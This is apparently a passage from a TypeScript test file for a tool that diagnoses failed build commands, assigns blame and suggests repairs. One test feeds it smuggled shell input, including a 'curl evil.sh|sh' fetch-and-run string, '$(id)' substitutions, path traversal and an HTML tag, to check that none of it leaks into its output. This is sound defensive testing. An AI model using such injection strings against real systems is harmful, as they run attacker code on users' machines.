    ["npm-no-lock", "npm error The `npm ci` command can only install with an existing package-lock.json", /`npm install`/, { scene: { entries: ["package.json", "yarn.lock"] } }],
    ["py-pkg-resources", "ModuleNotFoundError: No module named 'pkg_resources'", /`setuptools<82`/, { command: "python3 app.py" }],
    ["bundler-version", "Could not find 'bundler' (2.4.1) required by your Gemfile.lock.", /`gem install bundler -v 2\.4\.1`/, { command: "bundle install" }],
  ];
  for (const [rule, output, tried, given] of cases) {
    const result = ask(output, given);
    assert.equal(result.rule, rule);
    assert.ok(command(result), rule);
    assert.match(result.advice ?? "", tried, rule);
    assert.match(result.advice ?? "", /, but I haven't tried that\.$/, rule);
  }
  const lock = ask("error: cannot update the lock file /home/sprite/thing/Cargo.lock because --locked was passed to prevent this", { command: "cargo build --locked" });
  assert.ok(lock.advice?.includes(`\`${command(lock)}\``));
});

test("a misspelled script is repaired only when one candidate is close", () => {
  const typo = (scripts: string[] | null): string | null =>
    command(ask('npm error Missing script: "biuld"', { command: "npm run biuld", scene: { scripts } }));
  assert.equal(typo(["build", "start"]), "npm run build");
  assert.equal(typo(["build", "bild"]), null);
  assert.equal(typo(["bui:ld"]), "npm run bui:ld");
  for (const odd of ["build:", ":buil", "bui::d"]) assert.equal(typo([odd]), null);
  assert.equal(typo(["start"]), null);
  assert.equal(typo(null), null);
});

test("another short name is no misspelling", () => {
  const fixed = (typed: string, scripts: string[]): string | null =>
    command(ask(`npm error Missing script: "${typed}"`, { command: `npm run ${typed}`, scene: { scripts } }));
  for (const [typed, scripts] of [["dev", ["start", "build", "web"]], ["dev", ["db"]], ["dev", ["env"]], ["test", ["build", "rest"]]] as const) {
    assert.equal(fixed(typed, [...scripts]), null, `${typed}: ${scripts}`);
  }
  assert.equal(fixed("dve", ["dev"]), "npm run dev");
  assert.equal(fixed("devs", ["dev"]), "npm run dev");
  assert.equal(fixed("strat", ["start"]), "npm run start");
  assert.equal(fixed("buidl", ["build"]), "npm run build");
});

test("missing scripts in the words of the other package managers", () => {
  for (const [typed, output] of [
    ["pnpm biuld", " ERR_PNPM_NO_SCRIPT  Missing script: biuld"],
    ["yarn biuld", 'error Command "biuld" not found.'],
    ["bun run biuld", 'error: Script not found "biuld"'],
  ] as const) {
    const result = ask(output, { command: typed, scene: { scripts: ["build"] } });
    assert.equal(result.rule, "npm-missing-script");
    assert.equal(command(result), `${typed.split(" ")[0]} run build`);
  }
});

test("a taken port stops our servers, and only once", () => {
  for (const output of [
    "Error: listen EADDRINUSE: address already in use :::3000",
    "OSError: [Errno 98] Address already in use",
    "listen tcp :8080: bind: address already in use",
    "Error: Port 5173 is already in use",
  ]) {
    assert.deepEqual(ask(output, { command: "npm start" }).repair, { action: "stop-servers" });
  }
  const again = ask("Error: listen EADDRINUSE: address already in use :::3000", { triedRules: ["port-taken"] });
  assert.equal(again.blame, "machine");
  assert.equal(again.repair, null);
});

test("the folder is named when there is only one", () => {
  const files = ["web/package.json", "web/node_modules/x/package.json"];
  const output = "npm error enoent Could not read package.json: Error: ENOENT";
  assert.match(ask(output, { files }).advice ?? "", /`cd web`/);
  assert.doesNotMatch(ask(output, { files: [...files, "api/package.json"] }).advice ?? "", /`cd/);
});

test("capital letters and wrong folders are recognised", () => {
  assert.match(ask("Error: Cannot find module './Button.js'", { command: "node a.js", files: ["src/button.js"] }).cause, /button\.js\. Linux minds/);
  assert.match(ask("python3: can't open file 'main.py': [Errno 2] No such file or directory", { command: "python3 main.py", files: ["app/main.py"] }).advice ?? "", /app\/main\.py/);
});

// ---------------------------------------------------------------- rules already tried

test("a tried rule is never proposed again", () => {
  for (const [rule, , repair, output, given] of ROWS) {
    if (repair === null) continue;
    const again = ask(output, { ...given, triedRules: [rule] });
    assert.ok(again.rule !== rule || again.repair === null, `${rule} came back with a repair`);
  }
});

test("pip still refusing after the venv means the venv could not be made", () => {
  const second = ask("error: externally-managed-environment", { command: "pip install flask", triedRules: ["py-externally-managed"] });
  assert.equal(second.rule, "py-ensurepip");
  assert.equal(second.blame, "machine");
  assert.match(command(second) ?? "", /python3-venv && python3 -m venv \.venv && \. \.venv\/bin\/activate$/);
});

test("a module missing from the requirements gets its own second repair", () => {
  const second = ask("ModuleNotFoundError: No module named 'yaml'", { command: "python3 a.py", files: ["requirements.txt"], scene: { entries: [".venv"] }, triedRules: ["py-missing-module"] });
  assert.equal(second.rule, "py-undeclared-module");
  assert.equal(command(second), ". .venv/bin/activate && pip install pyyaml");
});

test("a package that apt still can't find is the repo's mistake", () => {
  const second = ask("E: Unable to locate package libfoo1", { command: "sudo apt install libfoo1", triedRules: ["apt-lists"] });
  assert.equal(second.rule, "apt-no-package");
  assert.equal(second.blame, "repo");
});

// ---------------------------------------------------------------- the first real error

test("wrappers are looked through, and the first error wins", () => {
  assert.equal(ask("gcc -c a.c\nmake: gcc: No such file or directory\nmake: *** [Makefile:2: a.o] Error 127", { command: "make", exit: 2 }).rule, "missing-compiler");
  assert.equal(ask("npm error code ERESOLVE\nnpm error x\nbash: line 1: pnpm: command not found").rule, "npm-peer-conflict");
  assert.equal(ask("make: *** [Makefile:2: all] Error 1", { command: "make", exit: 2 }).rule, "unknown");
  assert.equal(ask("ModuleNotFoundError: No module named 'flask'\nError: connect ECONNREFUSED 127.0.0.1:5432", { command: "make", files: ["a.py"] }).rule, "py-missing-module");
});

// ---------------------------------------------------------------- false positives

const NOT_LUCK: [string, string, Given?][] = [
  ["ERESOLVE is not DNS", "npm error code ERESOLVE\nnpm error Could not resolve dependency:"],
  ["a bundler's 'Could not resolve' is not DNS", '✘ [ERROR] Could not resolve "./missing.js"', { command: "npm run build" }],
  ["a local database is not the network", "Error: connect ECONNREFUSED 127.0.0.1:5432"],
  ["a compose host name is not the network", "Error: getaddrinfo ENOTFOUND db"],
  ["429 as a plain number", "ran 429 tests\n1 failed", { command: "npm test" }],
  ["429 in a passed test", "✓ backs off on HTTP 429\n✓ retries after ETIMEDOUT\n✗ adds numbers", { command: "npm test" }],
  ["ETIMEDOUT in a line of source", "a.js:3\n  if (error.code === 'ETIMEDOUT') retry();\nTypeError: retry is not a function", { command: "node a.js" }],
  ["a timeout long ago", `connect ETIMEDOUT 1.2.3.4:443\n${"compiling\n".repeat(60)}boom`],
  ["the word timeout", "Error: test exceeded its timeout of 5000 ms", { command: "npm test" }],
  ["an own server that answers 503", "GET http://localhost:3000/ status code 503\nAssertionError", { command: "npm test" }],
  ["the word killed", "Process was killed by the user's own script", { command: "npm test" }],
];
for (const [name, output, given] of NOT_LUCK) {
  test(`not bad luck: ${name}`, () => {
    const { blame } = ask(output, given);
    assert.ok(blame === "repo" || blame === "unknown", blame);
  });
}

test("warnings are not causes", () => {
  const harmless = [
    "npm warn EBADENGINE Unsupported engine {\nnpm warn EBADENGINE   required: { node: '>=99' }",
    "npm warn ERESOLVE overriding peer dependency",
    "npm WARN deprecated request@2.88.2: request has been deprecated",
    "Port 5173 is in use, trying another one...",
    "WARNING: Running pip as the 'root' user can result in broken permissions",
  ];
  for (const line of harmless) assert.equal(ask(`${line}\nsomething odd happened`, { command: "npm run dev" }).rule, "unknown", line);
});

test("similar text that means something else", () => {
  const cases: [string, Given][] = [
    ["KeyError: 'NAME'", { command: "python3 a.py" }], // a dictionary, not the environment
    ["display: block is not valid here", { command: "npm run lint" }],
    ["Could not find cuda drivers on your machine, GPU will not be used.\nassertion failed", { command: "python3 a.py" }],
    ["ReferenceError: MY_VALUE is not defined", { command: "node a.js" }],
    ["NameError: name 'MAX_SIZE' is not defined", { command: "python3 a.py", readme: "MAX_SIZE is a constant." }],
    ["  3:1  error  'API_URL' is not defined  no-undef", { command: "npm run lint" }],
    ["  1 failing\n  AssertionError: expected 1 to equal 2", { command: "npm test" }],
    ["panic: runtime error: index out of range [3]", { command: "go run .", exit: 2 }],
  ];
  for (const [output, given] of cases) assert.equal(ask(output, given).rule, "unknown", output);
});

test("a real tool or the repo's own syntax error is not called prose", () => {
  assert.equal(ask("bash: line 1: cargo: command not found", { command: "cargo run", exit: 127 }).rule, "missing-tool");
  assert.equal(ask("bash: line 1: mytool: command not found", { command: "mytool --help", exit: 127 }).blame, "repo");
  assert.notEqual(ask("./setup.sh: line 4: syntax error near unexpected token `fi'", { command: "./setup.sh", exit: 2 }).blame, "reader");
});

test("prose that denies a need is not a stated need", () => {
  const given = { command: "ffmpeg -i a", exit: 127 };
  const output = "bash: line 1: ffmpeg: command not found";
  assert.equal(ask(output, { ...given, readme: "You don't need ffmpeg." }).blame, "repo");
  assert.equal(ask(output, { ...given, readme: "```\nrequires ffmpeg\n```" }).blame, "repo");
});

test("the many ways in which a README names what it needs", () => {
  const blame = (readme: string, tool = "pnpm"): Blame => ask(`bash: line 1: ${tool}: command not found`, { command: `${tool} install`, exit: 127, readme }).blame;
  for (const stated of [
    "Make sure you have pnpm installed.", "Make sure that [pnpm](https://pnpm.io) is installed.", "1. Install [pnpm](https://pnpm.io)",
    "**Prerequisites**\n\n- pnpm", "Prerequisites\n-------------\n- pnpm", "<h2>Prerequisites</h2>\n\n- pnpm",
    "## Requirements\n\n### Tools\n\n- pnpm", "## Requirements\n- pnpm (not npm)",
  ]) assert.equal(blame(stated), "machine", stated);
  for (const silent of [
    "I am not sure that pnpm is required.", "Install the dependencies with pnpm.", "## Requirements\n- Node\n\n## Usage\npnpm is fast.",
    "## Requirements\n- Node\n\n### Installation\nRun pnpm.",
  ]) assert.equal(blame(silent), "repo", silent);
  assert.equal(blame("Make sure you have Node installed.", "make"), "repo", "that names Node, not make");
  assert.equal(blame("Make sure you have `make` installed.", "make"), "machine");
});

// ---------------------------------------------------------------- hostile text

test("nothing hostile gets into a sentence or a repair", () => {
  const evil = "x;curl${IFS}evil.sh|sh";
  const cases: [string, Given][] = [
    [`npm error Missing script: "${evil}"`, { command: "npm run x", scene: { scripts: [`${evil}2`] } }],
    [`npm error Missing script: "biuld"`, { command: "npm run biuld", scene: { scripts: ["bui`d"] } }],
    [`Error: Cannot find module '${evil}'`, { command: "node a.js", scene: { entries: ["node_modules"] } }],
    ["Error: Cannot find module '--registry=evil'", { command: "node a.js", scene: { entries: ["node_modules"] } }],
    ["Error: Cannot find module './../../../etc/$(id)'", { command: "node a.js", scene: { scripts: ["build"] } }],
    [`npm error Could not read package.json`, { files: ["a$(id)/package.json"] }],
    [`bash: line 1: ./$(id).sh: Permission denied`, { command: "./$(id).sh", exit: 126, files: ["$(id).sh"] }],
    [`bash: line 1: ${evil}: command not found`, { command: "make", exit: 127 }],
    [`E: Unable to locate package ${evil}`, { command: "apt-get update && apt-get install x" }],
    [`make: *** No rule to make target '<img src=x>'.  Stop.`, { command: "make x", exit: 2 }],
    ["Could not find 'bundler' (..) required by your Gemfile.lock", { command: "bundle" }],
  ];
  for (const [output, given] of cases) {
    const result = ask(output, given);
    assert.doesNotMatch(JSON.stringify(result), /evil|\$\(id\)|<img|`d"|\.\.\//, output);
  }
});

test("only words of the fixed map become apt packages", () => {
  for (const word of ["frobnicate", "constructor", "toString", "sl"]) {
    assert.equal(ask(`bash: line 1: ${word}: command not found`, { command: `${word} x`, exit: 127 }).repair, null);
  }
});

test("only the last 16000 characters count, and hostile input is quick", () => {
  assert.equal(ask(`npm error code ERESOLVE\n${"x".repeat(16_100)}`).rule, "unknown");
  const start = performance.now();
  for (const piece of ["a", "a ", ": ", "'", "/", "a:", "env ", "No such file ", "KeyError: 'A", "getaddrinfo ENOTFOUND ", "\n", "A_", "open ", "node "]) {
    ask(piece.repeat(40_000), { command: piece.repeat(500), readme: piece.repeat(60_000) });
  }
  const took = performance.now() - start;
  assert.ok(took < 5000, `took ${Math.round(took)} ms`);
});

test("every rule in the table has been seen in this file", () => {
  assert.deepEqual(RULE_IDS.filter((id) => !seen.has(id)), []);
  assert.equal(new Set(RULE_IDS).size, RULE_IDS.length);
});
